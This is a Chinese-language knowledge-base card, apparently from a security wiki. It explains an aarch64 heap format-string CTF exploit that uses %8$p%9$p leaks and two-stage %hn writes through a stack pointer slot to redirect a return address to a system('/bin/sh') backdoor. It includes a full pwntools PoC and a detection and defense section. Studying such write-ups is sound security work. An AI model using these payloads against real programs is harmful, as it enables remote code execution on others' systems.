---
id: binary-pwn-format-string-aarch64-heap-nonstack-argslot-hn-return-low16
title: aarch64 堆题 show 把堆内容直接当格式串：非栈上格式化字符串用栈上指针槽两级 %hn 把返回地址低 16 位改成后门
type: scenario
domain: binary
path: binary/pwn/format-string
technique: aarch64-heap-format-string-argslot-two-stage-hn-return-low16
tags:
- pwn
- format-string
- non-stack
- aarch64
- heap
- argslot-chain
- pie
- ret2text
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1161
  verified_at: '2026-12-13T14:01:56+08:00'
  notes: 已对照原文与图04-05核对：show 为 printf(chunklist[idx[0]&0xF], idx) 堆上格式串（已按图更正引用），后门 sub_D40 为 system(/bin/sh)，函数带 _stack_chk_guard；exp 的 %8$p/%9$p 泄露与两级 %hn 跳板（%8$hn 改 arg12 槽指针低16位、%12$hn 经该槽改返回地址低16位）与图/原文一致；变参槽号与偏移为题目实测值；未复测。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-aarch64-heap-nonstack-argslot-hn-return-low16/
draft: false
kb_aliases:
- aarch64 格式化字符串
- 堆上格式串
- 非栈上格式化字符串跳板
- 变参槽指针链
- '%8$hn %12$hn'
- PIE 低 16 位改返回地址
---

## 一句话结论

当 aarch64 堆题只有 add/edit/show、而 show 用 `printf((const char *)chunklist[idx[0] & 0xF], idx)` 把堆块内容直接当格式串打印时，格式串本体在堆上（非栈上格式化字符串），不能把目标地址拼在输入尾部；此时先 `edit` 为 `%8$p%9$p` 泄出栈指针与 PIE，再分两轮：第一轮 `%{stack_low16}c%8$hn` 把某个变参槽里保存的栈指针低 16 位改成返回地址槽地址（造跳板），第二轮 `%{backdoor_low16}c%12$hn` 经该槽把函数返回地址低 16 位改成程序自带后门，show 返回即 `system("/bin/sh")`。

## 原理

- **非栈上格式化字符串**：`printf` 的格式串来自堆块内容而不是栈上缓冲区，无法像栈上题那样把目标地址附在格式串末尾、用 `%K$n` 直接写作；能利用的只有 `printf` 调用现场栈上现成的变参槽（aarch64 上前 8 个变参在 x1–x7 与溢出区，后续在栈上）。
- **两轮 add/edit/show 的复用**：`show` 只打印 `chunklist[idx]` 指向的内容，攻击者可以先 `edit` 同一/新块为第一段格式串并 `show` 触发写入，再 `edit` 为第二段格式串并再次 `show`，从而在同一进程里做多次格式化写入（本题 add/edit/show 无 delete，堆块内容可随时改）。
- **aarch64 上的两级跳板**：指针 8 字节，`%hn` 只写 2 字节——恰好够改一个 64K 窗口内的低 16 位。`%8$hn` 写的是“第 8 个变参槽所保存的地址”处的 2 字节：该槽保存的指针指向更靠内的另一个变参槽（arg12）。把它的低 16 位改成 `stack-0x18`（返回地址槽），arg12 槽里的指针就指向了函数返回地址；随后 `%12$hn` 把后门地址低 16 位写到该返回地址上。
- **为什么只改低 16 位就够**：二进制开启 PIE，但后门函数与当前返回地址同属一个映像、同一 64K 段（高 48 位相同），`%hn` 覆写低 16 位即可把控制流改到后门；栈指针的低 16 位改动也足以在同一栈区内从 arg12 槽指向返回地址槽。
- **为什么无溢出也能劫持**：本题有栈 canary，但整条链不写栈缓冲区边界之外，只通过 `%hn` 定点改两个 2 字节值（指针槽与返回地址槽），canary 不参与校验。
- **泄露**：`%8$p` 打印 arg8 的指针值（栈地址，用于算 `stack-0x18`），`%9$p` 打印一个代码指针（减去静态偏移得到 PIE 基址，再加后门偏移）。

## 触发条件

- aarch64 Linux 程序，菜单式堆管理（add/edit/show，无 delete 也可），`show` 把块内容作为 `printf` 的第一个参数。
- 格式串在堆/其他非常驻栈的位置，输入尾部拼地址不可行。
- `printf` 调用现场的栈上存在“某变参槽保存的指针指向另一变参槽”的跳板（可用 `%K$p` 逐个摸排确认），且返回地址与目标函数在同一个 64K 段内（PIE 页内偏移固定）。
- 程序自带后门（`system("/bin/sh")`）或能改到 PLT 等固定偏移目标。
- 每轮格式串长度可控（`edit` 可写入足够长的 `%<大数>c`）。

## 利用步骤

1. 用 add 申请一个可写块，`edit` 为 `%8$p%9$p`，`show` 触发；从输出解析第一个栈指针 `stack` 与第二个代码指针，代码指针减静态偏移得 PIE 基址，`backdoor = pie + 后门偏移`。
2. 定位跳板：确认 arg8 保存的指针指向 arg12 槽（`%8$p` 落在栈上、`%12$hn` 能写到返回地址即验证成立；不成立时在 `%6$p`–`%20$p` 中换槽位）。
3. 计算 `ret = stack - 0x18`（返回地址槽地址，偏移按目标栈帧实测）。第一轮：add 新块并 `edit` 为 `"%{ret&0xffff}c%8$hn"`，`show` 执行——把 arg12 槽里的指针低 16 位改成返回地址槽。
4. 第二轮：add 新块并 `edit` 为 `"%{backdoor&0xffff}c%12$hn"`，`show` 执行——把返回地址低 16 位改成后门。
5. `show` 返回（菜单函数返回）时跳到后门 `system("/bin/sh")`，在交互中读 flag。

## PoC

```python
from pwn import *

context(os='linux', arch='aarch64', log_level='debug')
io = remote('target', 5555)
# 本地调试：qemu-aarch64 -L /usr/aarch64-linux-gnu/ -g 1234 ./pwn，gdb-multiarch target remote

menu = "Your choice: "
def add(idx, size):
    io.sendlineafter(menu, str(97))
    io.sendlineafter("PFdata index: ", str(idx))
    io.sendlineafter("PFData size: ", str(size))

def edit(idx, cont):
    io.sendlineafter(menu, str(101))
    io.sendlineafter("PFdata index: ", str(idx))
    io.sendafter("Database content: ", cont)

def show(idx):
    io.sendlineafter(menu, str(115))
    io.sendlineafter("PFdata index: ", str(idx))

add(0, 0x400)
edit(0, b'%8$p%9$p')
show(0)
io.recvuntil(b'Database content: ')
stack = int(io.recv(12), 16)            # %8$p：arg8 保存的栈指针
ret = stack - 0x18                      # 返回地址槽
pie = int(io.recv(12), 16) - 0xea0      # %9$p：代码指针 - 静态偏移
backdoor = pie + 0xD40                  # system("/bin/sh")

add(1, 0x400)
edit(1, f"%{ret & 0xffff}c%8$hn".encode())      # 跳板：改 arg12 槽指针低 16 位
show(1)

add(2, 0x400)
edit(2, f"%{(backdoor & 0xffff)}c%12$hn".encode())  # 返回地址低 16 位 -> 后门
show(2)

io.interactive()
```

（变参槽号 8/12、`stack-0x18`、PIE 偏移 0xea0、后门偏移 0xD40 均为该题实测值；aarch64 需用 gdb-multiarch + qemu 调试。）

## 变体与关联

- 32 位 i386 的同族形态（堆/`.bss` 格式串 + ebp 链两级跳板 + `%hhn`/`%hn`）见 [[binary-pwn-format-string-nonstack-ebp-chain-bss-shellcode]]；本卡是 aarch64 版本，槽位为 8 字节、用 `%hn` 写低 16 位、目标是 PIE 后门。
- 变体：若跳板槽指向的不是返回地址而是 GOT/函数指针，可同理改到后门或 PLT；若栈上没有现成跳板，可先用 `%K$p` 泄露栈地址再寻找“槽指向槽”的链。
- 变体：PIE + 64 位下若无法保证同 64K 段，需要 `%hhn` 逐字节写或分多轮 `%hn` 写完整 8 字节。
- 边界：`printf` 改用固定格式串、`show` 不打印用户内容、或栈上没有任何可用指针槽时链断；开启 FORTIFY 不影响 `%n` 定点写。

## 检测与防御

- 代码层：禁止 `printf(user_controlled)`，一律 `printf("%s", buf)`；对堆内容输出使用长度受限的 `write`/`fwrite`。
- 编译/部署：开启 PIE 并不能阻止低 16 位改写，可叠加 Full RELRO、移除后门函数、对敏感函数地址做完整性校验。
- 检测：请求中出现 `%8$p%9$p` 等连续 `%N$p` 探测、随后的 `%<大数>c%N$hn` 写入模式；aarch64 进程返回地址被改到同映像另一函数的调用栈特征。
